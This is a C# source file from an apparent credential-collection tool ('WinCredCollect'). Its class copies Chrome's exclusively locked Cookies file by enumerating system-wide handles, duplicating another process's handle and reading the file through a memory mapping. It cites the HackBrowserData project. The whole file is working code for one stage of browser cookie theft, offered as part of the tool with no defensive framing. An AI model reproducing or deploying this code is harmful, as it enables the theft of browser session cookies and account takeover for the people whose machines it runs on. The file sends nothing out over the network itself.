using System;
using System.Collections.Generic;
using System.ComponentModel;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using WinCredCollect.Core;

namespace WinCredCollect.IO
{
    /// <summary>
    /// Copy Chrome Cookies (EXCLUSIVE lock) via NtQuerySystemInformation + DuplicateHandle + file mapping.
    /// See HackBrowserData RFC-009.
    /// </summary>
    public static class LockedFileCopy
    {
        private const int SystemExtendedHandleInformation = 64;
        private const uint STATUS_INFO_LENGTH_MISMATCH = 0xC0000004;
        private const uint PROCESS_DUP_HANDLE = 0x0040;
        private const uint DUPLICATE_SAME_ACCESS = 0x00000002;
        private const uint FILE_TYPE_DISK = 0x0001;
        private const uint PAGE_READONLY = 0x02;
        private const uint FILE_MAP_READ = 0x0004;

        public static bool TryCopy(string srcPath, string dstPath)
        {
            try
            {
                var h = FindFileHandle(srcPath);
                if (h == IntPtr.Zero) return false;
                try
                {
                    var data = ReadViaMapping(h);
                    if (data == null) return false;
                    File.WriteAllBytes(dstPath, data);
                    return true;
                }
                finally
                {
                    CloseHandle(h);
                }
            }
            catch (Exception ex)
            {
                Log.Debug("LockedFileCopy: {0}", ex.Message);
                return false;
            }
        }

        private static string StableSuffix(string path)
        {
            var lower = path.Replace('/', '\\').ToLowerInvariant();
            int i = lower.IndexOf(@"\appdata\local\", StringComparison.Ordinal);
            if (i < 0) i = lower.IndexOf(@"\appdata\roaming\", StringComparison.Ordinal);
            if (i >= 0) return lower.Substring(i + 1); // include appdata\...
            return Path.GetFileName(lower);
        }

        private static IntPtr FindFileHandle(string targetPath)
        {
            string suffix = StableSuffix(targetPath);
            IntPtr current = GetCurrentProcess();
            foreach (var entry in QueryHandles())
            {
                uint pid = (uint)entry.UniqueProcessId.ToInt64();
                if (pid == 0) continue;
                IntPtr proc = OpenProcess(PROCESS_DUP_HANDLE, false, pid);
                if (proc == IntPtr.Zero) continue;
                IntPtr dup = IntPtr.Zero;
                try
                {
                    if (!DuplicateHandle(proc, entry.HandleValue, current, out dup, 0, false, DUPLICATE_SAME_ACCESS))
                        continue;
                    if (GetFileType(dup) != FILE_TYPE_DISK)
                    {
                        CloseHandle(dup); dup = IntPtr.Zero; continue;
                    }
                    string name = GetPath(dup);
                    if (!string.IsNullOrEmpty(name) && StableSuffix(name).EndsWith(suffix, StringComparison.Ordinal))
                    {
                        var keep = dup; dup = IntPtr.Zero; // transfer ownership
                        return keep;
                    }
                }
                finally
                {
                    if (dup != IntPtr.Zero) CloseHandle(dup);
                    CloseHandle(proc);
                }
            }
            return IntPtr.Zero;
        }

        private static byte[] ReadViaMapping(IntPtr fileHandle)
        {
            LARGE_INTEGER li;
            if (!GetFileSizeEx(fileHandle, out li))
                return null;
            long size = li.QuadPart;
            if (size <= 0 || size > int.MaxValue) return null;

            IntPtr mapping = CreateFileMapping(fileHandle, IntPtr.Zero, PAGE_READONLY, 0, 0, null);
            if (mapping == IntPtr.Zero) return null;
            try
            {
                IntPtr view = MapViewOfFile(mapping, FILE_MAP_READ, 0, 0, UIntPtr.Zero);
                if (view == IntPtr.Zero) return null;
                try
                {
                    var buf = new byte[size];
                    Marshal.Copy(view, buf, 0, (int)size);
                    return buf;
                }
                finally { UnmapViewOfFile(view); }
            }
            finally { CloseHandle(mapping); }
        }

        private static string GetPath(IntPtr handle)
        {
            var sb = new StringBuilder(1024);
            uint n = GetFinalPathNameByHandle(handle, sb, (uint)sb.Capacity, 0);
            if (n == 0) return null;
            var s = sb.ToString();
            if (s.StartsWith(@"\\?\")) s = s.Substring(4);
            return s;
        }

        private static IEnumerable<HandleEntry> QueryHandles()
        {
            int size = 4 * 1024 * 1024;
            while (size <= 256 * 1024 * 1024)
            {
                IntPtr buf = Marshal.AllocHGlobal(size);
                try
                {
                    int retLen;
                    uint status = NtQuerySystemInformation(SystemExtendedHandleInformation, buf, size, out retLen);
                    if (status == STATUS_INFO_LENGTH_MISMATCH)
                    {
                        size *= 2;
                        continue;
                    }
                    if (status != 0) yield break;

                    long count = Marshal.ReadIntPtr(buf).ToInt64();
                    int offset = IntPtr.Size * 2;
                    // SYSTEM_HANDLE_TABLE_ENTRY_INFO_EX
                    int entrySize = IntPtr.Size + IntPtr.Size + IntPtr.Size + 4 + 2 + 2 + 4 + 4;

                    for (long i = 0; i < count; i++)
                    {
                        int o = offset + (int)(i * entrySize);
                        if (o + entrySize > size) break;
                        yield return new HandleEntry
                        {
                            UniqueProcessId = Marshal.ReadIntPtr(buf, o + IntPtr.Size),
                            HandleValue = Marshal.ReadIntPtr(buf, o + IntPtr.Size * 2)
                        };
                    }
                    yield break;
                }
                finally
                {
                    Marshal.FreeHGlobal(buf);
                }
            }
        }

        private struct HandleEntry
        {
            public IntPtr UniqueProcessId;
            public IntPtr HandleValue;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct LARGE_INTEGER
        {
            public long QuadPart;
        }

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool GetFileSizeEx(IntPtr hFile, out LARGE_INTEGER lpFileSize);

        [DllImport("ntdll.dll")]
        private static extern uint NtQuerySystemInformation(int infoClass, IntPtr buf, int len, out int returnLength);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr OpenProcess(uint access, bool inherit, uint pid);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool DuplicateHandle(IntPtr hSourceProcess, IntPtr hSource, IntPtr hTargetProcess, out IntPtr lpTarget, uint access, bool inherit, uint options);

        [DllImport("kernel32.dll")]
        private static extern IntPtr GetCurrentProcess();

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool CloseHandle(IntPtr h);

        [DllImport("kernel32.dll")]
        private static extern uint GetFileType(IntPtr h);

        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern uint GetFinalPathNameByHandle(IntPtr hFile, StringBuilder lpszFilePath, uint cchFilePath, uint dwFlags);

        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        private static extern IntPtr CreateFileMapping(IntPtr hFile, IntPtr attrs, uint protect, uint maxHigh, uint maxLow, string name);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr MapViewOfFile(IntPtr hMapping, uint access, uint offHigh, uint offLow, UIntPtr bytes);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool UnmapViewOfFile(IntPtr view);
    }
}
